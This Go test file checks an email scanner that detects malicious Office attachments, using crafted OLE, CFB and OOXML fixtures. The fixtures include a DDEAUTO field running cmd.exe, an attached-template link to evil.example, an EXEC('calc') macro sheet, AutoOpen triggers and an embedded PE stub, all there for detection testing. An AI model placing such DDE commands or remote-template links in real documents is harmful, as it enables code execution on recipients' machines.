package scanners

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/binary"
	"encoding/json"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/izm1chael/mailhook/pipeline"
)

func oleTestUTF16LE(b *bytes.Buffer, s string) {
	for _, r := range s {
		_ = binary.Write(b, binary.LittleEndian, uint16(r))
	}
}

// oleTestCompound builds a minimal OLE-like blob: magic, a padded header,
// UTF-16LE stream names and arbitrary stream content.
func oleTestCompound(streamNames []string, content string) []byte {
	var b bytes.Buffer
	b.Write(oleCompoundMagic)
	if pad := 512 - b.Len(); pad > 0 {
		b.Write(make([]byte, pad))
	}
	for _, name := range streamNames {
		oleTestUTF16LE(&b, name)
	}
	b.WriteString(content)
	return b.Bytes()
}

// oleTestPE builds the smallest buffer that passes the MZ/PE validation.
func oleTestPE() []byte {
	pe := make([]byte, 0x100)
	copy(pe, "MZ")
	binary.LittleEndian.PutUint32(pe[0x3c:], 0x80)
	copy(pe[0x80:], "PE\x00\x00")
	return pe
}

func oleTestZip(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var b bytes.Buffer
	zw := zip.NewWriter(&b)
	for name, body := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return b.Bytes()
}

func oleTestScan(t *testing.T, s *OLEInspect, filename string, raw []byte) (pipeline.ScanResult, []OLEFinding) {
	t.Helper()
	r := s.Scan(context.Background(), &pipeline.Email{
		Attachments: []pipeline.Attachment{{
			Filename:    filename,
			Extension:   ".doc",
			ContentType: "application/msword",
			Raw:         raw,
		}},
	})
	var findings []OLEFinding
	if len(r.Matches) > 0 {
		if err := json.Unmarshal(r.Matches, &findings); err != nil {
			t.Fatalf("matches are not []OLEFinding: %v (%s)", err, r.Matches)
		}
	}
	return r, findings
}

func oleTestHasToken(findings []OLEFinding, token string) bool {
	for _, f := range findings {
		if f.Token == token {
			return true
		}
	}
	return false
}

func TestOLEInspectCompoundMacroAutoExecAndPE(t *testing.T) {
	raw := oleTestCompound([]string{"VBA", "_VBA_PROJECT"}, "AutoOpen"+string(oleTestPE()))
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.doc", raw)
	if r.Verdict != "malicious" || r.Score < 90 {
		t.Fatalf("verdict = %q score = %v, want malicious 90", r.Verdict, r.Score)
	}
	for _, token := range []string{"ole_macro", "ole_autoexec", "ole_embedded_executable"} {
		if !oleTestHasToken(findings, token) {
			t.Errorf("missing token %q in %+v", token, findings)
		}
	}
}

func TestOLEInspectCompoundClean(t *testing.T) {
	raw := oleTestCompound([]string{"WordDocument", "1Table"}, "ordinary document text")
	r, findings := oleTestScan(t, NewOLEInspect(), "clean.doc", raw)
	if r.Verdict != "clean" || len(findings) != 0 {
		t.Fatalf("verdict = %q findings = %+v, want clean", r.Verdict, findings)
	}
}

func TestOLEInspectOOXMLMacroAutoExecDDEAndExternalLink(t *testing.T) {
	raw := oleTestZip(t, map[string]string{
		"[Content_Types].xml":          `<?xml version="1.0"?><Types/>`,
		"word/document.xml":            `<w:document><w:fldSimple w:instr=" DDEAUTO c:\\windows\\system32\\cmd.exe &quot;/k calc&quot; "/></w:document>`,
		"word/vbaProject.bin":          "attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\nEnd Sub\r\n",
		"word/_rels/settings.xml.rels": `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>`,
	})
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.docm", raw)
	if r.Verdict != "malicious" {
		t.Fatalf("verdict = %q, want malicious (%+v)", r.Verdict, findings)
	}
	for _, token := range []string{"ooxml_macro", "ooxml_autoexec", "dde_field", "ooxml_external_link"} {
		if !oleTestHasToken(findings, token) {
			t.Errorf("missing token %q in %+v", token, findings)
		}
	}
}

func TestOLEInspectOOXMLXLMMacroSheet(t *testing.T) {
	raw := oleTestZip(t, map[string]string{
		"[Content_Types].xml":       `<?xml version="1.0"?><Types/>`,
		"xl/macrosheets/sheet1.xml": `<worksheet><sheetData><row><c><f>EXEC("calc")</f></c></row></sheetData></worksheet>`,
	})
	r, findings := oleTestScan(t, NewOLEInspect(), "book.xlsm", raw)
	if r.Verdict != "suspicious" {
		t.Fatalf("verdict = %q, want suspicious (%+v)", r.Verdict, findings)
	}
	if !oleTestHasToken(findings, "xlm_macro") {
		t.Fatalf("missing xlm_macro in %+v", findings)
	}
}

func TestOLEInspectMalformedInputsDoNotPanic(t *testing.T) {
	s := NewOLEInspect()
	cases := [][]byte{
		nil,
		oleCompoundMagic, // magic only
		append(append([]byte{}, oleCompoundMagic...), []byte("MZ")...), // dangling MZ
		[]byte("PK\x03\x04garbage-not-a-zip"),                          // zip magic, broken package
		oleTestZip(t, map[string]string{"readme.txt": "not an office file"}),
	}
	for i, raw := range cases {
		r, _ := oleTestScan(t, s, "case.doc", raw)
		if r.Scanner != "oleinspect" {
			t.Fatalf("case %d: scanner = %q", i, r.Scanner)
		}
	}
}

func TestOLEInspectDisabled(t *testing.T) {
	s := NewOLEInspect()
	s.SetEnabled(false)
	r, _ := oleTestScan(t, s, "invoice.doc", oleTestCompound([]string{"VBA"}, "AutoOpen"))
	if r.Verdict != "skip" || !strings.Contains(r.Detail, "disabled") {
		t.Fatalf("verdict = %q detail = %q, want skip/disabled", r.Verdict, r.Detail)
	}
}

func TestAttachIndexFoldAcrossChunkBoundary(t *testing.T) {
	const chunk = 1 << 20
	want := chunk - 3
	data := bytes.Repeat([]byte("x"), want)
	data = append(data, []byte("NeEdLe")...)
	if got := attachIndexFold(data, "needle"); got != want {
		t.Fatalf("attachIndexFold = %d, want %d", got, want)
	}
}

func TestAttachIndexUTF16LE(t *testing.T) {
	var b bytes.Buffer
	b.WriteString("noise")
	oleTestUTF16LE(&b, "AutoOpen")
	b.WriteString("tail")
	if got := attachIndexUTF16LE(b.Bytes(), "AutoOpen"); got != len("noise") {
		t.Fatalf("attachIndexUTF16LE = %d, want %d", got, len("noise"))
	}
	if got := attachIndexUTF16LE(b.Bytes(), "Workbook_Open"); got != -1 {
		t.Fatalf("attachIndexUTF16LE(missing) = %d, want -1", got)
	}
}

// oleTestStream is one stream placed in a crafted compound file.
type oleTestStream struct {
	name    string
	content []byte
}

// oleTestCFB builds a valid version-3 Compound File Binary whose root storage
// holds one 4096-byte stream per entry. 4096 is exactly the mini-stream
// cutoff, so every stream lives in the regular FAT and no mini FAT/mini stream
// is needed. The file is small but structurally valid: header, one FAT sector,
// one directory sector and the stream sectors.
func oleTestCFB(t *testing.T, streams []oleTestStream) []byte {
	t.Helper()
	if len(streams) == 0 || len(streams) > 3 {
		t.Fatalf("oleTestCFB supports 1..3 streams, got %d", len(streams))
	}
	const (
		sectorSize    = 512
		streamSectors = 8 // 4096 bytes: exactly the mini-stream cutoff
		fatSector     = 0
		dirSector     = 1
		firstData     = 2
		endOfChain    = 0xFFFFFFFE
		freeSector    = 0xFFFFFFFF
		fatMarker     = 0xFFFFFFFD
		noStream      = 0xFFFFFFFF
	)
	totalSectors := firstData + streamSectors*len(streams)
	buf := make([]byte, sectorSize+totalSectors*sectorSize)

	// Header.
	copy(buf, oleCompoundMagic)
	binary.LittleEndian.PutUint16(buf[24:], 0x003E)     // minor version
	binary.LittleEndian.PutUint16(buf[26:], 3)          // major version
	binary.LittleEndian.PutUint16(buf[28:], 0xFFFE)     // byte order
	binary.LittleEndian.PutUint16(buf[30:], 9)          // sector shift (512)
	binary.LittleEndian.PutUint16(buf[32:], 6)          // mini sector shift (64)
	binary.LittleEndian.PutUint32(buf[44:], 1)          // number of FAT sectors
	binary.LittleEndian.PutUint32(buf[48:], dirSector)  // first directory sector
	binary.LittleEndian.PutUint32(buf[56:], 4096)       // mini stream cutoff
	binary.LittleEndian.PutUint32(buf[60:], endOfChain) // first mini FAT sector
	binary.LittleEndian.PutUint32(buf[68:], endOfChain) // first DIFAT sector
	for i := 0; i < 109; i++ {
		binary.LittleEndian.PutUint32(buf[76+4*i:], freeSector)
	}
	binary.LittleEndian.PutUint32(buf[76:], fatSector) // DIFAT[0]

	// FAT: one entry per sector.
	fatOff := sectorSize + fatSector*sectorSize
	fat := func(i int, v uint32) { binary.LittleEndian.PutUint32(buf[fatOff+4*i:], v) }
	for i := 0; i < 128; i++ {
		fat(i, freeSector)
	}
	fat(fatSector, fatMarker)
	fat(dirSector, endOfChain)
	for s := range streams {
		for j := 0; j < streamSectors; j++ {
			sn := firstData + s*streamSectors + j
			if j == streamSectors-1 {
				fat(sn, endOfChain)
			} else {
				fat(sn, uint32(sn+1))
			}
		}
	}

	// Directory: root entry, then one stream entry per stream, linked as
	// right siblings of the root's child.
	dirOff := sectorSize + dirSector*sectorSize
	entry := func(idx int, name string, typ byte, right, child, start uint32, size uint64) {
		base := dirOff + idx*128
		u16 := utf16.Encode([]rune(name))
		for i, v := range u16 {
			binary.LittleEndian.PutUint16(buf[base+2*i:], v)
		}
		binary.LittleEndian.PutUint16(buf[base+64:], uint16((len(u16)+1)*2))
		buf[base+66] = typ
		buf[base+67] = 1 // black
		binary.LittleEndian.PutUint32(buf[base+68:], noStream)
		binary.LittleEndian.PutUint32(buf[base+72:], right)
		binary.LittleEndian.PutUint32(buf[base+76:], child)
		binary.LittleEndian.PutUint32(buf[base+116:], start)
		binary.LittleEndian.PutUint64(buf[base+120:], size)
	}
	entry(0, "Root Entry", 5, noStream, 1, endOfChain, 0)
	for i, s := range streams {
		right := uint32(noStream)
		if i+1 < len(streams) {
			right = uint32(i + 2)
		}
		entry(i+1, s.name, 2, right, noStream,
			uint32(firstData+i*streamSectors), streamSectors*sectorSize)
	}

	// Stream contents, zero padded to the sector-aligned stream size.
	for i, s := range streams {
		off := sectorSize + (firstData+i*streamSectors)*sectorSize
		copy(buf[off:], s.content)
	}
	return buf
}

// TestOLEInspectCFBWalksStreams verifies the mscfb path reads real CFB stream
// contents: a trigger spanning a sector boundary, a PE inside a stream and a
// VBA-named container are all found.
func TestOLEInspectCFBWalksStreams(t *testing.T) {
	module := make([]byte, 4096)
	copy(module, []byte("Attribute VB_Name = \"Module1\"\r\n"))
	copy(module[510:], []byte("AutoOpen")) // spans the sector boundary at 512
	copy(module[1024:], oleTestPE())

	raw := oleTestCFB(t, []oleTestStream{
		{name: "Module1", content: module},
		{name: "Macros", content: []byte("Workbook_Open")},
	})

	// The crafted file must be parsed, not handled by the raw fallback.
	var findings []OLEFinding
	seen := make(map[string]struct{})
	if !oleInspectCFBStreams(context.Background(), "invoice.doc", raw, &findings, seen) {
		t.Fatal("crafted CFB did not parse")
	}
	for _, token := range []string{"ole_macro", "ole_autoexec", "ole_embedded_executable"} {
		if !oleTestHasToken(findings, token) {
			t.Errorf("CFB walk: missing token %q in %+v", token, findings)
		}
	}

	// And end to end through Scan.
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.doc", raw)
	if r.Verdict != "malicious" {
		t.Fatalf("verdict = %q, want malicious (%+v)", r.Verdict, findings)
	}
}

func TestOLEMacroPath(t *testing.T) {
	cases := []struct {
		name string
		path []string
		want bool
	}{
		{"Module1", []string{"VBA"}, true},
		{"VBA", nil, true},
		{"Macros", nil, true},
		{"vbaProject.bin", []string{"Word"}, true},
		{"WordDocument", nil, false},
		{"1Table", nil, false},
	}
	for _, tc := range cases {
		if got := oleMacroPath(tc.name, tc.path); got != tc.want {
			t.Errorf("oleMacroPath(%q, %v) = %v, want %v", tc.name, tc.path, got, tc.want)
		}
	}
}
